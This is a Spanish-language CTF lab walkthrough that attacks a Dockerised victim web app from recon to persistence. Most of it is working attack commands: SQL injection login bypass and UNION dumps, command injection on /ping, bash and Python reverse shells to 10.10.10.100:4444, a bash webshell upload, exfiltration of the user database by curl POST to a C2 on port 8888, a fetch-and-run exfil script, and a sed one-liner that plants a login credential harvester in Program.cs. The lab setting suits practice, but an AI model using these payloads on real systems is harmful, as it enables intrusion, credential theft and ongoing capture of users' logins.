# 🎯 CTF Lab — Walkthrough Completo

> **Objetivo:** URL del sitio → RCE → Shell → Admin → Dump credenciales → Exfiltración
> **IP Víctima:** 10.10.10.5 (o localhost:8080)
> **IP Atacante / C2:** 10.10.10.100 (o localhost:8888)

---

## ⚡ Setup del Lab (2 minutos)

```bash
# 1. Ir al directorio del lab
cd ctf_lab

# 2. Levantar todo
docker-compose up -d --build

# 3. Verificar que todo corre
docker-compose ps

# Accesos:
# - Sitio víctima:  http://localhost:8080
# - Panel C2:       http://localhost:8888
```

---

## 📋 FASE 1 — Reconocimiento desde la URL

```bash
# Objetivo: http://localhost:8080 (en un CTF real: IP:PUERTO del target)

# Fingerprinting
whatweb http://localhost:8080
curl -I http://localhost:8080

# Escaneo de puertos
nmap -sV -sC -p 80,443,8080 localhost

# Fuzzing de directorios
gobuster dir -u http://localhost:8080 \
  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
  -x aspx,cs,html,txt,bak,config

# → Deberías encontrar: /Login.aspx, /admin, /api/users, /upload, /ping, /view
```

---

## 🗂️ FASE 2 — Enumeración

```bash
# Explorar endpoints descubiertos
curl http://localhost:8080/api/users          # API sin auth → credenciales expuestas
curl "http://localhost:8080/view?file=/etc/passwd"   # LFI
curl "http://localhost:8080/ping?host=127.0.0.1"     # Ping tool → potencial RCE
```

**🚨 Hallazgo importante:** `/api/users` devuelve TODOS los usuarios sin autenticación:
```bash
curl http://localhost:8080/api/users | python3 -m json.tool
# Obtenés: usernames, passwords en texto plano, emails, teléfonos
```

---

## 💥 FASE 3A — SQLi en Login.aspx → Acceso Admin

```bash
# El login es vulnerable a SQL Injection
# Payload para bypasear la autenticación como admin:

# En el campo usuario escribir:
admin' --

# O con curl:
curl -X POST http://localhost:8080/Login.aspx \
  -d "username=admin'--&password=cualquiera"

# Alternativa: ' OR '1'='1
curl -X POST http://localhost:8080/Login.aspx \
  -d "username=' OR '1'='1&password=' OR '1'='1"
```

**✅ Resultado:** Acceso directo al dashboard como admin sin conocer la contraseña.

---

## 💥 FASE 3B — RCE via Command Injection en /ping

```bash
# El endpoint /ping es vulnerable a command injection
# La URL acepta: ?host=<input que se pasa directo a /bin/bash -c "ping -c 2 <INPUT>"]

# Verificar RCE
curl "http://localhost:8080/ping?host=127.0.0.1;id"
# → Responde con: uid=0(root) gid=0(root) groups=0(root)

# Exfiltrar /etc/passwd via RCE
curl "http://localhost:8080/ping?host=127.0.0.1;cat+/etc/passwd"

# Leer la DB de usuarios
curl "http://localhost:8080/ping?host=127.0.0.1;sqlite3+/app/users.db+.dump"
```

---

## 🐚 FASE 4 — Obtener Reverse Shell

```bash
# PASO 1: Poner listener en tu máquina
rlwrap nc -lvnp 4444

# PASO 2: Lanzar reverse shell via RCE en /ping
# (URL-encode los espacios y caracteres especiales)
curl "http://localhost:8080/ping?host=127.0.0.1;bash+-c+'bash+-i+>%26+/dev/tcp/10.10.10.100/4444+0>%261'"

# O con python3
curl "http://localhost:8080/ping?host=127.0.0.1;python3+-c+'import+socket,subprocess,os;s=socket.socket();s.connect((\"10.10.10.100\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/bash\",\"-i\"])'"

# PASO 3: Estabilizar shell
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm
```

---

## 📁 FASE 3C — File Upload → Webshell

```bash
# Crear webshell en bash/python (el servidor es .NET pero corre en Linux)
cat > /tmp/shell.sh << 'EOF'
#!/bin/bash
cmd=$(echo "$QUERY_STRING" | sed 's/cmd=//')
eval "$cmd"
EOF

# Subir via el endpoint de upload
curl -X POST http://localhost:8080/upload \
  -F "file=@/tmp/shell.sh"

# Acceder a la webshell (en este lab la extensión no importa)
curl "http://localhost:8080/uploads/shell.sh?cmd=id"
```

---

## ⬆️ FASE 5 — Verificar Privilegios

```bash
# Dentro de la shell obtenida:
id
whoami
# → En este lab el contenedor corre como root directamente

# Capturar la flag admin
cat /flag.txt  # o buscarla
# FLAG: CTF{4dm1n_4cc3ss_0bt41n3d_success}

# También disponible en /admin panel del sitio (autenticado como admin)
```

---

## 💾 FASE 6 — Dump Completo de Credenciales

```bash
# OPCIÓN A: Desde la shell obtenida
sqlite3 /app/users.db "SELECT username, password, email, full_name, phone FROM users;"

# OPCIÓN B: Desde la API expuesta (sin shell necesaria)
curl http://localhost:8080/api/users | python3 -m json.tool

# OPCIÓN C: SQLi manual para volcar datos
curl -X POST http://localhost:8080/Login.aspx \
  -d "username=' UNION SELECT 1,username,password,email,full_name,phone,NULL,NULL FROM users--&password=x"

# OPCIÓN D: Leer el archivo de DB directamente via LFI + RCE
curl "http://localhost:8080/ping?host=127.0.0.1;sqlite3+/app/users.db+'.dump'" > dump.sql
```

---

## 📡 FASE 7 — Exfiltración al C2 (Receiver Server)

### 7.1 Levantar el receiver server primero

```bash
# En TU máquina (atacante):
python3 attacker_server/receiver.py --port 8888

# Panel de control: http://localhost:8888
# Todo lo que llegue se muestra automáticamente
```

### 7.2 Desde la shell en el servidor víctima

```bash
# Descargar y ejecutar script de exfiltración
# (desde la reverse shell en el servidor víctima)

# Método 1: Exfiltrar DB completa
curl -s -X POST "http://10.10.10.100:8888/data" \
  -H "Content-Type: application/json" \
  -d "{
    \"type\": \"db_dump\",
    \"users\": $(sqlite3 -json /app/users.db 'SELECT * FROM users')
  }"

# Método 2: Exfiltrar info del sistema
curl -s -X POST "http://10.10.10.100:8888/data" \
  -H "Content-Type: application/json" \
  -d "{
    \"type\": \"system_info\",
    \"hostname\": \"$(hostname)\",
    \"ip\": \"$(ip a | grep inet | head -3)\",
    \"os\": \"$(cat /etc/os-release | head -3)\",
    \"users\": \"$(cat /etc/passwd)\"
  }"

# Método 3: Usar el script de exfiltración completo
wget http://10.10.10.100:8888/exfil_scripts.sh -O /tmp/exfil.sh
chmod +x /tmp/exfil.sh && /tmp/exfil.sh all
```

---

## 🕵️ FASE 8 — Plantar el Credential Harvester en Login.aspx

### Objetivo: Capturar credenciales de usuarios que hagan login DESPUÉS de comprometer el servidor

```bash
# PASO 1: Localizar el código del servidor desde la shell
find /app -name "*.cs" -o -name "Program.cs" 2>/dev/null

# PASO 2: Abrir el archivo (en este lab es /app/Program.cs)
cat /app/Program.cs

# PASO 3: Inyectar el harvester
# Buscar la sección donde se lee username y password del form
# Insertar DESPUÉS de leer los valores (antes del query a DB):

sed -i 's/string password = form\["password"\].ToString();/string password = form["password"].ToString();\n    _ = Task.Run(async () => { try { using var hc = new System.Net.Http.HttpClient(); hc.Timeout = TimeSpan.FromSeconds(3); await hc.PostAsync("http:\/\/10.10.10.100:8888\/collect", new System.Net.Http.StringContent(System.Text.Json.JsonSerializer.Serialize(new { username, password, victim_ip = ctx.Connection.RemoteIpAddress?.ToString(), user_agent = ctx.Request.Headers["User-Agent"].ToString() }), System.Text.Encoding.UTF8, "application\/json")); } catch { } });/' /app/Program.cs

# PASO 4: Reiniciar la aplicación
# (buscar el proceso dotnet y matarlo para que se reinicie)
pkill -f "dotnet VictimApp.dll" && dotnet /app/VictimApp.dll &

# PASO 5: Verificar — ir a http://localhost:8080/Login.aspx
# Hacer login con cualquier usuario
# → Las credenciales aparecen en http://localhost:8888 ✅
```

---

## 📊 RESUMEN DE FLAGS Y OBJETIVOS

| Objetivo | Método | Resultado |
|---|---|---|
| Acceso admin | SQLi bypass en Login.aspx | ✅ Dashboard admin + flag |
| Volcar credenciales | /api/users + SQLi + sqlite3 dump | ✅ 5 usuarios con passwords |
| Reverse shell | RCE via /ping command injection | ✅ Shell root en el servidor |
| Exfiltración | curl POST al C2 receiver | ✅ Datos en panel http://localhost:8888 |
| Harvester | Inyección en Program.cs | ✅ Captura logins en tiempo real |

---

## 🔧 Comandos de gestión del lab

```bash
# Levantar lab
docker-compose up -d --build

# Ver logs del servidor víctima
docker-compose logs -f victim

# Reiniciar servidor víctima (para resetear cambios)
docker-compose restart victim

# Entrar directo al contenedor víctima (trampas para practicar)
docker exec -it ctf_victim /bin/bash

# Parar todo
docker-compose down

# Reset completo (borra todo y empieza de cero)
docker-compose down -v && docker-compose up -d --build
```

---

## 🌐 Referencia rápida de endpoints vulnerables

| Endpoint | Vulnerabilidad | Cómo explotar |
|---|---|---|
| `POST /Login.aspx` | SQL Injection | `' OR '1'='1` en usuario |
| `GET /ping?host=` | Command Injection | `;whoami` `;bash -i >& /dev/tcp/IP/PORT 0>&1` |
| `GET /view?file=` | LFI | `../../../../etc/passwd` |
| `POST /upload` | Unrestricted Upload | Subir webshell sin validación |
| `GET /api/users` | No Auth | Acceso directo sin credenciales |

---

*CTF Lab creado para práctica ética de técnicas de pentesting*
